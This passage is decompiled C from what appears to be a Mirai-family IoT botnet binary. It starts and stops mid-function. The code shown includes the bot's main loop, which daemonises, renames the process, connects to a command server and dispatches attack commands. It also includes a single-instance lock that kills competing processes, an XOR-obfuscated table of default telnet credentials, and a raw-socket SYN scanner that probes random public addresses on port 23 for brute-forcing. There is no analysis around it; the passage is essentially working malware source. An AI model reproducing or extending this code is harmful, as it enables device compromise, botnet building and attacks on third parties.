    if ((bVar1) && (iVar14 = iVar14 + 1, iVar14 == 3)) {
      return 1;
    }
  }
  else {
    iVar24 = 0;
    while (pcVar10 = fgets(acStack_2f0,0x100,__stream), pcVar10 != (char *)0x0) {
      if (iVar24 == 2) {
        fclose(__stream);
        goto LAB_00012d8c;
      }
      iVar24 = iVar24 + 1;
    }
    fclose(__stream);
    if (iVar24 == 0) goto LAB_00012d74;
  }
LAB_00012d8c:
  if ((((sStack_118.st_ctim.tv_sec != 0) &&
       (tVar13 = time((time_t *)0x0), tVar13 - sStack_118.st_ctim.tv_sec < 3)) &&
      ((pcVar10 = strstr(acStack_20f0,DAT_00013284), pcVar10 != (char *)0x0 ||
       (((pcVar10 = strstr(acStack_20f0,DAT_00013288), pcVar10 != (char *)0x0 ||
         (pcVar10 = strstr(acStack_20f0,DAT_0001328c), pcVar10 != (char *)0x0)) ||
        (pcVar10 = strstr(acStack_20f0,DAT_00013290), pcVar10 != (char *)0x0)))))) && (iVar14 == 2))
  {
    return 1;
  }
  iVar14 = *DAT_00013250;
  if (0x1ff < iVar14) {
LAB_00012ab8:
    piVar15 = DAT_00013254;
    memmove(DAT_00013254,DAT_00013254 + 4,0x1ff0);
    piVar15[0x7fc] = param_1;
    piVar15[0x7fe] = 0;
    piVar15[0x7ff] = 0;
    return 0;
  }
  piVar15 = (int *)(iVar14 * 0x10);
  piVar9 = (int *)((int)piVar15 + (int)DAT_00013254);
  iVar14 = iVar14 + 1;
  piVar17 = DAT_00013254;
LAB_00012588:
  *(int *)((int)piVar15 + (int)piVar17) = param_1;
  piVar15 = DAT_00013250;
  piVar9[2] = 0;
  piVar9[3] = 0;
  *piVar15 = iVar14;
  return 0;
}

// ---- anti_gdb_entry @ 000138ac ----

void anti_gdb_entry(void)

{
  *DAT_000138c0 = DAT_000138bc;
  return;
}

// ---- ensure_single_instance @ 000138c4 ----

void ensure_single_instance(void)

{
  int *piVar1;
  char *pcVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  sockaddr local_2c;
  undefined4 local_1c;
  
  local_1c = 1;
  iVar3 = socket(2,1,0);
  piVar1 = DAT_00013a18;
  *DAT_00013a18 = iVar3;
  if (iVar3 != -1) {
    setsockopt(iVar3,1,2,&local_1c,4);
    iVar3 = *piVar1;
    uVar4 = fcntl(iVar3,3,0);
    fcntl(iVar3,4,uVar4 | 0x800);
    pcVar2 = DAT_00013a1c;
    if (*DAT_00013a1c == '\0') {
      local_2c.sa_data._2_4_ = *(undefined4 *)DAT_00013a20;
    }
    else {
      local_2c.sa_data[2] = '\x7f';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\x01';
    }
    local_2c.sa_data[0] = -0x4c;
    local_2c.sa_data[1] = 'M';
    piVar5 = __GI___errno_location();
    *piVar5 = 0;
    local_2c.sa_family = 2;
    iVar3 = bind(*piVar1,&local_2c,0x10);
    if (iVar3 == -1) {
      if ((*piVar5 == 99) && (*pcVar2 != '\0')) {
        *DAT_00013a1c = '\0';
      }
      local_2c.sa_data[2] = '\0';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\0';
      local_2c.sa_family = 2;
      local_2c.sa_data[0] = -0x4c;
      local_2c.sa_data[1] = 'M';
      connect(*piVar1,&local_2c,0x10);
      sleep(5);
      close(*piVar1);
      killer_kill_by_port(0x4db4);
      ensure_single_instance();
    }
    else {
      listen(*DAT_00013a18,1);
    }
  }
  return;
}

// ---- main @ 00013cd0 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  undefined4 *puVar2;
  uint *puVar3;
  uint *puVar4;
  undefined1 uVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  void *__buf;
  __pid_t _Var9;
  uint uVar10;
  int *piVar11;
  ssize_t sVar12;
  uint uVar13;
  int extraout_r1;
  undefined4 uVar14;
  int local_59c;
  undefined1 auStack_598 [1024];
  fd_set local_198;
  fd_set local_118;
  undefined1 auStack_98 [32];
  undefined1 auStack_78 [32];
  sockaddr sStack_58;
  timeval local_48;
  timeval tStack_40;
  socklen_t local_38;
  socklen_t local_34;
  size_t local_30;
  ushort local_2a [3];
  
  local_30 = 0;
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_00014438);
  uVar6 = util_local_addr();
  psVar1 = DAT_0001443c;
  psVar1->sa_data[0] = -0x17;
  puVar2 = DAT_00014444;
  psVar1->sa_data[1] = '\x12';
  *(undefined4 *)(psVar1->sa_data + 2) = DAT_00014440;
  *puVar2 = uVar6;
  psVar1->sa_family = 2;
  table_init();
  puVar2 = DAT_00014448;
  *DAT_00014448 = DAT_0001444c;
  ensure_single_instance();
  rand_init();
  util_zero(auStack_98,0x20);
  if ((param_1 == 2) && (iVar7 = util_strlen(param_2[1]), iVar7 < 0x20)) {
    util_strcpy(auStack_98,param_2[1]);
    uVar14 = param_2[1];
    uVar6 = util_strlen(uVar14);
    util_zero(uVar14,uVar6);
  }
  util_strcpy(*param_2,DAT_00014450);
  uVar6 = rand_next();
  iVar7 = util_strlen(*param_2);
  iVar8 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar6,0x14 - iVar7);
  rand_alphastr(auStack_78,iVar8 + extraout_r1);
  auStack_78[iVar8 + extraout_r1] = 0;
  prctl(0xf,DAT_00014454);
  table_unlock_val(1);
  __buf = (void *)table_retrieve_val(1,&local_30);
  write(1,__buf,local_30);
  write(1,DAT_00014458,1);
  table_lock_val(1);
  _Var9 = fork();
  if (0 < _Var9) {
    return 0;
  }
  _Var9 = setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  ioctl_keepalive();
  puVar3 = DAT_0001445c;
  scanner_init();
  jaws_scanner();
  huaweiscanner_scanner_init();
  gpon443_scanner();
  killer_init();
  local_59c = 0;
LAB_00013ee0:
  while( true ) {
    do {
      while( true ) {
        do {
          puVar4 = DAT_0001445c;
          local_118.fds_bits[0] = 0;
          iVar7 = 4;
          do {
            iVar8 = iVar7;
            *(undefined4 *)((int)local_118.fds_bits + iVar8) = 0;
            iVar7 = iVar8 + 4;
          } while (iVar8 + 4 != 0x80);
          local_198.fds_bits[0] = 0;
          iVar8 = iVar8 + -0x78;
          do {
            *(undefined4 *)((int)local_198.fds_bits + iVar8) = 0;
            iVar8 = iVar8 + 4;
          } while (iVar8 != 0x80);
          uVar10 = *DAT_00014460;
          if (uVar10 != 0xffffffff) {
            local_118.fds_bits[uVar10 >> 5] = local_118.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          if (*puVar3 == 0xffffffff) {
            uVar10 = socket(2,1,0);
            *puVar4 = uVar10;
            if (uVar10 != 0xffffffff) {
              uVar13 = fcntl(uVar10,3,0);
              fcntl(uVar10,4,uVar13 | 0x800);
              if ((code *)*puVar2 != (code *)0x0) {
                (*(code *)*puVar2)();
              }
              psVar1 = DAT_0001443c;
              uVar10 = *puVar4;
              *DAT_00014464 = '\x01';
              connect(uVar10,psVar1,0x10);
            }
          }
          if (*DAT_00014464 == '\0') {
            uVar10 = *puVar3;
            local_118.fds_bits[uVar10 >> 5] = local_118.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          else {
            uVar10 = *puVar3;
            local_198.fds_bits[uVar10 >> 5] = local_198.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          if ((int)uVar10 < (int)*DAT_00014460) {
            uVar10 = *DAT_00014460;
          }
          local_48.tv_sec = 10;
          local_48.tv_usec = 0;
          iVar7 = select(uVar10 + 1,&local_118,&local_198,(fd_set *)0x0,&local_48);
        } while (iVar7 == -1);
        if (iVar7 == 0) {
          iVar7 = local_59c +
                  ((int)((ulonglong)((longlong)DAT_00014468 * (longlong)local_59c) >> 0x20) -
                  (local_59c >> 0x1f)) * -6;
          local_59c = local_59c + 1;
          local_2a[0] = 0;
          if (iVar7 == 0) {
            send(*puVar3,local_2a,2,0x4000);
          }
        }
        puVar4 = DAT_0001445c;
        uVar10 = *DAT_00014460;
        if ((uVar10 != 0xffffffff) &&
           ((local_118.fds_bits[uVar10 >> 5] >> (uVar10 & 0x1f) & 1U) != 0)) {
          local_34 = 0x10;
          accept(uVar10,&sStack_58,&local_34);
          scanner_kill();
          huaweiscanner_scanner_kill();
          gpon443_kill();
          jaws_kill();
          killer_kill();
          attack_kill_all();
          kill(-_Var9,9);
          exit(0);
        }
        if (*DAT_00014464 == '\0') break;
        uVar10 = *puVar3;
        iVar7 = local_198.fds_bits[uVar10 >> 5];
        *DAT_00014464 = '\0';
        puVar4 = DAT_0001445c;
        if ((iVar7 >> (uVar10 & 0x1f) & 1U) == 0) {
          if (uVar10 != 0xffffffff) {
            close(uVar10);
          }
          *puVar4 = 0xffffffff;
          sleep(1);
        }
        else {
          local_34 = 0;
          local_38 = 4;
          getsockopt(uVar10,1,4,&local_34,&local_38);
          if (local_34 == 0) {
            uVar5 = util_strlen(auStack_98);
            local_2a[0] = CONCAT11(local_2a[0]._1_1_,uVar5);
            uVar6 = util_local_addr();
            *DAT_00014444 = uVar6;
            send(*puVar4,DAT_00014470,4,0x4000);
            send(*puVar4,local_2a,1,0x4000);
            if ((byte)local_2a[0] != 0) {
              send(*puVar4,auStack_98,(uint)(byte)local_2a[0],0x4000);
            }
          }
          else {
            close(*puVar4);
            *puVar4 = 0xffffffff;
            uVar10 = rand_next();
            sleep(uVar10 + (uint)((ulonglong)uVar10 * (ulonglong)DAT_0001446c >> 0x23) * -10 + 1);
          }
        }
      }
      uVar10 = *puVar3;
    } while ((uVar10 == 0xffffffff) ||
            ((local_118.fds_bits[uVar10 >> 5] >> (uVar10 & 0x1f) & 1U) == 0));
    local_2a[0] = 0;
    piVar11 = __GI___errno_location();
    *piVar11 = 0;
    sVar12 = recv(*puVar4,local_2a,2,0x4002);
    if (sVar12 == -1) goto LAB_00014348;
    if (sVar12 == 0) break;
    if (local_2a[0] == 0) {
      recv(*puVar4,local_2a,2,0x4000);
    }
    else {
      uVar10 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
      local_2a[0] = (ushort)uVar10;
      if (uVar10 < 0x401) {
        *piVar11 = 0;
        sVar12 = recv(*puVar4,auStack_598,uVar10,0x4002);
        if (sVar12 == -1) goto LAB_00014348;
        if (sVar12 == 0) break;
        recv(*puVar4,local_2a,2,0x4000);
        uVar10 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
        local_2a[0] = (ushort)uVar10;
        recv(*puVar4,auStack_598,uVar10,0x4000);
        if (local_2a[0] != 0) {
          attack_parse(auStack_598);
        }
      }
      else {
        close(*puVar4);
        *puVar4 = 0xffffffff;
      }
    }
  }
LAB_00014358:
  if (*puVar3 != 0xffffffff) {
    close(*puVar3);
  }
  *DAT_0001445c = 0xffffffff;
  sleep(1);
  goto LAB_00013ee0;
LAB_00014348:
  if (*piVar11 == 4 || *piVar11 == 0xb) goto LAB_00013ee0;
  goto LAB_00014358;
}

// ---- scanner_kill @ 00014c80 ----

void scanner_kill(void)

{
  kill(*DAT_00014ca4,9);
  return;
}

// ---- add_auth_entry @ 00014d70 ----

void add_auth_entry(undefined4 param_1,undefined4 param_2,short param_3)

{
  short sVar1;
  int *piVar2;
  int *piVar3;
  short *psVar4;
  void *pvVar5;
  int iVar6;
  void *pvVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  
  piVar3 = DAT_00014ec8;
  piVar2 = DAT_00014ec4;
  pvVar5 = realloc((void *)*DAT_00014ec8,(*DAT_00014ec4 + 1) * 0x10);
  iVar9 = *piVar2;
  *piVar3 = (int)pvVar5;
  iVar6 = util_strlen(param_1);
  pvVar7 = malloc(iVar6 + 1U);
  util_memcpy(pvVar7,param_1,iVar6 + 1U);
  if (0 < iVar6) {
    iVar10 = 0;
    do {
      *(byte *)(iVar10 + (int)pvVar7) = *(byte *)(iVar10 + (int)pvVar7) ^ 4;
      iVar10 = iVar10 + 1;
    } while (iVar10 != iVar6);
  }
  iVar10 = *piVar2;
  *(char *)(iVar10 * 0x10 + *piVar3 + 0xc) = (char)iVar6;
  *(void **)((int)pvVar5 + iVar9 * 0x10) = pvVar7;
  iVar9 = *piVar3;
  iVar6 = util_strlen(param_2);
  pvVar5 = malloc(iVar6 + 1U);
  util_memcpy(pvVar5,param_2,iVar6 + 1U);
  if (0 < iVar6) {
    iVar11 = 0;
    do {
      *(byte *)(iVar11 + (int)pvVar5) = *(byte *)(iVar11 + (int)pvVar5) ^ 4;
      iVar11 = iVar11 + 1;
    } while (iVar11 != iVar6);
  }
  iVar8 = *piVar2;
  iVar11 = iVar8 * 0x10;
  *(char *)(iVar11 + *piVar3 + 0xd) = (char)iVar6;
  psVar4 = DAT_00014ecc;
  sVar1 = *DAT_00014ecc;
  param_3 = param_3 + sVar1;
  iVar11 = iVar11 + *piVar3;
  *(short *)(iVar11 + 10) = param_3;
  *(short *)(iVar11 + 8) = sVar1;
  *(void **)(iVar10 * 0x10 + iVar9 + 4) = pvVar5;
  *piVar2 = iVar8 + 1;
  *psVar4 = param_3;
  return;
}

// ---- scanner_init @ 00014ed0 ----

void scanner_init(void)

{
  byte *pbVar1;
  byte *pbVar2;
  undefined2 uVar3;
  __pid_t _Var4;
  int iVar5;
  time_t tVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  int *piVar10;
  ssize_t sVar11;
  undefined4 uVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  uint uVar15;
  uint uVar16;
  int *__buf;
  uint extraout_r1;
  int extraout_r1_00;
  size_t __n;
  char cVar17;
  byte bVar18;
  int iVar19;
  char *pcVar20;
  int *piVar21;
  int *piVar22;
  undefined4 *puVar23;
  int *piVar24;
  uint uVar25;
  int iVar26;
  bool bVar27;
  int local_758;
  undefined1 auStack_74a [9];
  char local_741;
  uint local_73e;
  int local_73a;
  short local_736;
  ushort local_734;
  uint local_72e;
  byte local_729;
  fd_set local_160;
  fd_set local_e0;
  sockaddr local_60;
  int aiStack_4d [2];
  timeval local_44;
  socklen_t local_3c;
  uint local_38;
  int local_34;
  undefined1 auStack_2d [3];
  undefined2 local_2a [3];
  
  _Var4 = fork();
  *DAT_00015ed4 = _Var4;
  if (0 < _Var4 || _Var4 == -1) {
    return;
  }
  iVar5 = util_local_addr();
  *DAT_00015ed8 = iVar5;
  rand_init();
  tVar6 = time((time_t *)0x0);
  *DAT_00015edc = tVar6;
  pvVar7 = calloc(0x80,0x120);
  *DAT_00015ee0 = (int)pvVar7;
  local_34 = 0;
  do {
    iVar26 = *DAT_00015ee0;
    iVar5 = local_34 * 0x120;
    iVar19 = local_34 * 0x120;
    local_34 = local_34 + 1;
    *(undefined4 *)(iVar5 + iVar26 + 4) = 0xffffffff;
    *(undefined4 *)(iVar19 + iVar26 + 0xc) = 0;
  } while (local_34 < 0x80);
  iVar5 = socket(2,3,6);
  *DAT_00015ee4 = iVar5;
  if (iVar5 != -1) {
    uVar8 = fcntl(iVar5,3,0);
    fcntl(iVar5,4,uVar8 | 0x800);
    local_34 = 1;
    iVar5 = setsockopt(*DAT_00015ee4,0,3,&local_34,4);
    if (iVar5 == 0) {
      do {
        uVar8 = rand_next();
        pbVar1 = DAT_00015ee8;
      } while (((uVar8 << 0x10) >> 0x18 | (uVar8 & 0xff) << 8) < 0x400);
      *DAT_00015ee8 = *DAT_00015ee8 & 0xf5 | 5;
      *pbVar1 = *pbVar1 & 0x4f | 0x40;
      pbVar1[2] = 0;
      pbVar1[3] = 0x28;
      uVar3 = rand_next();
      iVar5 = DAT_00015eec;
      pbVar1 = DAT_00015ee8;
      bVar18 = *(byte *)(DAT_00015eec + 0xc);
      *(undefined2 *)(DAT_00015ee8 + 4) = uVar3;
      pbVar1[8] = 0x40;
      pbVar1[9] = 6;
      *(byte *)(iVar5 + 0xc) = bVar18 & 0x5f | 0x50;
      *(undefined2 *)(iVar5 + 2) = 0x1700;
      *(short *)(pbVar1 + 0x14) = (short)uVar8;
      uVar3 = rand_next();
      iVar5 = DAT_00015eec;
      pbVar1 = (byte *)(DAT_00015eec + 0xd);
      *(undefined2 *)(DAT_00015eec + 0xe) = uVar3;
      uVar14 = DAT_00015ef0;
      *(byte *)(iVar5 + 0xd) = *pbVar1 | 2;
      add_auth_entry(DAT_00015ef4,uVar14,10);
      add_auth_entry(DAT_00015ef4,DAT_00015ef8,10);
      add_auth_entry(DAT_00015ef4,DAT_00015efc,10);
      add_auth_entry(DAT_00015f00,DAT_00015f00,1);
      add_auth_entry(DAT_00015f04,DAT_00015f04,1);
      add_auth_entry(DAT_00015f08,DAT_00015f08,1);
      add_auth_entry(DAT_00015f0c,DAT_00015f0c,1);
      add_auth_entry(DAT_00015f10,DAT_00015f10,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f14,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f18,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f1c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f20,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f24,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f28,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f2c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f30,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f34,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f38,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f3c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f40,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f44,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f48,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ef4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f4c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f00,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f50,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f54,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f58,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f5c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f60,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f64,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f68,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f6c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f04,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f70,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f74,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f78,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f7c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f80,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f84,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f88,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f8c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f90,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f94,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f98,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f9c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fac,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fbc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fcc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fdc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fec,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f08,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ffc,1);
      add_auth_entry(DAT_00015ef4,DAT_00016000,1);
      add_auth_entry(DAT_00015ef4,DAT_00016004,1);
      do {
        iVar5 = *DAT_00015edc;
        if (local_758 != iVar5) {
          local_34 = 0;
          do {
            local_60.sa_data[10] = '\0';
            local_60.sa_data[0xb] = '\0';
            local_60.sa_data[0xc] = '\0';
            local_60.sa_data[0xd] = '\0';
            local_60.sa_family = 0;
            local_60.sa_data[0] = '\0';
            local_60.sa_data[1] = '\0';
            local_60.sa_data[2] = '\0';
            local_60.sa_data[3] = '\0';
            local_60.sa_data[4] = '\0';
            local_60.sa_data[5] = '\0';
            local_60.sa_data[6] = '\0';
            local_60.sa_data[7] = '\0';
            local_60.sa_data[8] = '\0';
            local_60.sa_data[9] = '\0';
            uVar3 = rand_next();
            pbVar1 = DAT_00015ee8;
            iVar19 = *DAT_00015ed8;
            *(undefined2 *)(DAT_00015ee8 + 4) = uVar3;
            *(int *)(pbVar1 + 0xc) = iVar19;
            do {
              do {
                do {
                  do {
                    uVar9 = rand_next();
                    pbVar1 = DAT_00015ee8;
                    uVar15 = uVar9 & 0xff;
                    uVar25 = uVar9 >> 8 & 0xff;
                  } while (uVar15 == 0 || uVar15 == 0x7f);
                } while (uVar15 == 3);
                bVar27 = 0x37 < uVar15;
                if (uVar15 != 0x38) {
                  bVar27 = uVar15 != 0xf;
                }
              } while ((((!bVar27 || (uVar15 == 0x38 || uVar15 == 0x10)) || (uVar15 == 10)) ||
                       (uVar15 == 0xc0 && uVar25 == 0xa8)) ||
                      (((((0xf < uVar25 && uVar15 == 0xac && (uVar25 < 0x20)) ||
                         ((0x3f < uVar25 && uVar15 == 100 && (uVar25 < 0x7f)))) ||
                        (uVar15 == 0xa9 && uVar25 == 0xff)) ||
                       (((0x11 < uVar25 && uVar15 == 0xc6 && (uVar25 < 0x14)) || (0xdf < uVar15)))))
                      );
              bVar27 = 10 < uVar15;
              if (uVar15 != 0xb) {
                bVar27 = uVar15 != 6;
              }
            } while ((((!bVar27 || (uVar15 == 0xb || uVar15 == 7)) ||
                      (uVar15 == 0x16 || uVar15 == 0x15)) || (uVar15 == 0x1c || uVar15 == 0x1a)) ||
                    (((uVar15 == 0x1e || uVar15 == 0x1d || (uVar15 == 0x37 || uVar15 == 0x21)) ||
                     (uVar15 == 0xd7 || uVar15 == 0xd6))));
            *(uint *)(DAT_00015ee8 + 0x10) =
                 uVar15 | (uVar25 << 0x10) >> 8 | (uVar9 >> 0x10 & 0xff) << 0x10 |
                 uVar9 & 0xff000000;
            pbVar1[10] = 0;
            pbVar1[0xb] = 0;
            uVar3 = checksum_generic(pbVar1,0x14);
            pbVar2 = DAT_00015ee8;
            pbVar1 = DAT_00015ee8 + 0x10;
            *(undefined2 *)(DAT_00015ee8 + 10) = uVar3;
            iVar19 = DAT_00015eec;
            *(undefined4 *)(DAT_00015eec + 4) = *(undefined4 *)pbVar1;
            *(undefined2 *)(iVar19 + 2) = 0x1700;
            *(undefined2 *)(iVar19 + 0x10) = 0;
            uVar3 = checksum_tcpudp(pbVar2,pbVar2 + 0x14,0x1400,0x14);
            pbVar1 = DAT_00015ee8;
            iVar19 = *DAT_00015ee4;
            local_60.sa_data._2_4_ = *(undefined4 *)(DAT_00015ee8 + 0x10);
            *(undefined2 *)(DAT_00015eec + 0x10) = uVar3;
            local_60.sa_data._0_2_ = *(undefined2 *)(DAT_00015eec + 2);
            local_60.sa_family = 2;
            sendto(iVar19,pbVar1,0x28,0x4000,&local_60,0x10);
            local_34 = local_34 + 1;
            local_758 = iVar5;
          } while (local_34 < 0x180);
        }
        piVar10 = __GI___errno_location();
        iVar5 = 0;
        while( true ) {
          do {
            *piVar10 = 0;
            uVar9 = recvfrom(*DAT_00015ee4,auStack_74a,0x5ea,0x4000,(sockaddr *)0x0,(socklen_t *)0x0
                            );
            if (((int)uVar9 < 1) || (*piVar10 == 0xb)) goto LAB_0001595c;
          } while (((((uVar9 < 0x28) ||
                     ((((local_73a != *DAT_00015ed8 || (local_741 != '\x06')) ||
                       (local_736 != 0x1700)) ||
                      (((uint)local_734 != (uVar8 & 0xffff) || ((local_729 & 2) == 0)))))) ||
                    ((local_729 & 0x10) == 0)) || (((local_729 & 4) != 0 || ((local_729 & 1) != 0)))
                   ) || (uVar9 = (local_72e >> 0x18 | (local_72e & 0xff0000) >> 8 |
                                  (local_72e & 0xff00) << 8 | local_72e << 0x18) - 1,
                        (uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                        uVar9 * 0x1000000) != local_73e));
          if (0x7f < iVar5) break;
          iVar19 = iVar5 * 0x120 + *DAT_00015ee0;
          if (*(int *)(iVar19 + 0xc) != 0) {
            iVar26 = *DAT_00015ee0 + (iVar5 + 1) * 0x120;
            do {
              iVar19 = iVar26;
              iVar5 = iVar5 + 1;
              if (iVar5 == 0x80) goto LAB_0001595c;
              iVar26 = iVar19 + 0x120;
            } while (*(int *)(iVar19 + 0xc) != 0);
          }
          if (iVar19 == 0) break;
          *(uint *)(iVar19 + 0x10) = local_73e;
          *(undefined2 *)(iVar19 + 0x14) = 0x1700;
          setup_connection();
        }
LAB_0001595c:
        local_e0.fds_bits[0] = 0;
        iVar5 = 4;
        do {
          iVar19 = iVar5 + 4;
          *(undefined4 *)((int)local_e0.fds_bits + iVar5) = 0;
          iVar5 = iVar19;
        } while (iVar19 != 0x80);
        local_160.fds_bits[0] = 0;
        iVar5 = 4;
        do {
          iVar19 = iVar5 + 4;
          *(undefined4 *)((int)local_160.fds_bits + iVar5) = 0;
          iVar5 = iVar19;
        } while (iVar19 != 0x80);
        uVar15 = 0;
        uVar9 = 0;
        local_34 = 0;
        do {
          iVar5 = local_34 * 0x120 + *DAT_00015ee0;
          uVar25 = *(uint *)(iVar5 + 0xc);
          if (uVar25 < 2) {
            uVar16 = 5;
          }
          else {
            uVar16 = 0x1e;
          }
          if (uVar25 != 0) {
            if (uVar16 < (uint)(*DAT_00015edc - *(int *)(iVar5 + 8))) {
              close(*(int *)(iVar5 + 4));
              uVar16 = *(uint *)(iVar5 + 0xc);
              uVar25 = uVar16;
              if (uVar16 < 3) {
                uVar25 = 0;
              }
              *(undefined4 *)(iVar5 + 4) = 0xffffffff;
              if (uVar16 < 3) {
                *(uint *)(iVar5 + 0xc) = uVar25;
                *(char *)(iVar5 + 0x11c) = (char)uVar25;
              }
              else {
                cVar17 = *(char *)(iVar5 + 0x11c) + '\x01';
                *(char *)(iVar5 + 0x11c) = cVar17;
                if (cVar17 == '\x1e') {
                  *(undefined4 *)(iVar5 + 0xc) = 0;
                  *(undefined1 *)(iVar5 + 0x11c) = 0;
                }
                else {
                  setup_connection(iVar5);
                }
              }
            }
            else if (uVar25 == 1) {
              uVar25 = *(uint *)(iVar5 + 4);
              if ((int)uVar9 < (int)uVar25) {
                uVar9 = uVar25;
              }
              local_160.fds_bits[uVar25 >> 5] =
                   local_160.fds_bits[uVar25 >> 5] | 1 << (uVar25 & 0x1f);
            }
            else {
              uVar25 = *(uint *)(iVar5 + 4);
              local_e0.fds_bits[uVar25 >> 5] = local_e0.fds_bits[uVar25 >> 5] | 1 << (uVar25 & 0x1f)
              ;
              if ((int)uVar15 < (int)uVar25) {
                uVar15 = uVar25;
              }
            }
          }
          local_34 = local_34 + 1;
        } while (local_34 < 0x80);
        local_44.tv_sec = 1;
        if ((int)uVar9 < (int)uVar15) {
          uVar9 = uVar15;
        }
        local_44.tv_usec = 0;
        select(uVar9 + 1,&local_e0,&local_160,(fd_set *)0x0,&local_44);
        tVar6 = time((time_t *)0x0);
        local_34 = 0;
        *DAT_00015edc = tVar6;
        do {
          piVar22 = (int *)(local_34 * 0x120 + *DAT_00015ee0);
          uVar9 = piVar22[1];
          if (uVar9 != 0xffffffff) {
            iVar5 = (uVar9 >> 5) * 4;
            uVar15 = uVar9 & 0x1f;
            if ((local_160.fds_bits[uVar9 >> 5] >> uVar15 & 1U) != 0) {
              local_3c = 4;
              local_38 = 0;
              iVar5 = getsockopt(uVar9,1,4,&local_38,&local_3c);
              if (iVar5 != 0 || local_38 != 0) {
                close(piVar22[1]);
                piVar22[3] = 0;
                piVar22[1] = -1;
                *(undefined1 *)(piVar22 + 0x47) = 0;
                goto LAB_00015c74;
              }
              piVar22[3] = 2;
              uVar14 = rand_next();
              __aeabi_uidivmod(uVar14,*DAT_00016014);
              if (0 < *DAT_00016018) {
                iVar19 = *DAT_0001601c;
                iVar5 = 0;
                do {
                  if (((uint)*(ushort *)(iVar19 + 8) <= (extraout_r1 & 0xffff)) &&
                     ((extraout_r1 & 0xffff) < (uint)*(ushort *)(iVar19 + 10))) goto LAB_00016924;
                  iVar5 = iVar5 + 1;
                  iVar19 = iVar19 + 0x10;
                } while (iVar5 != *DAT_00016018);
              }
              iVar19 = 0;
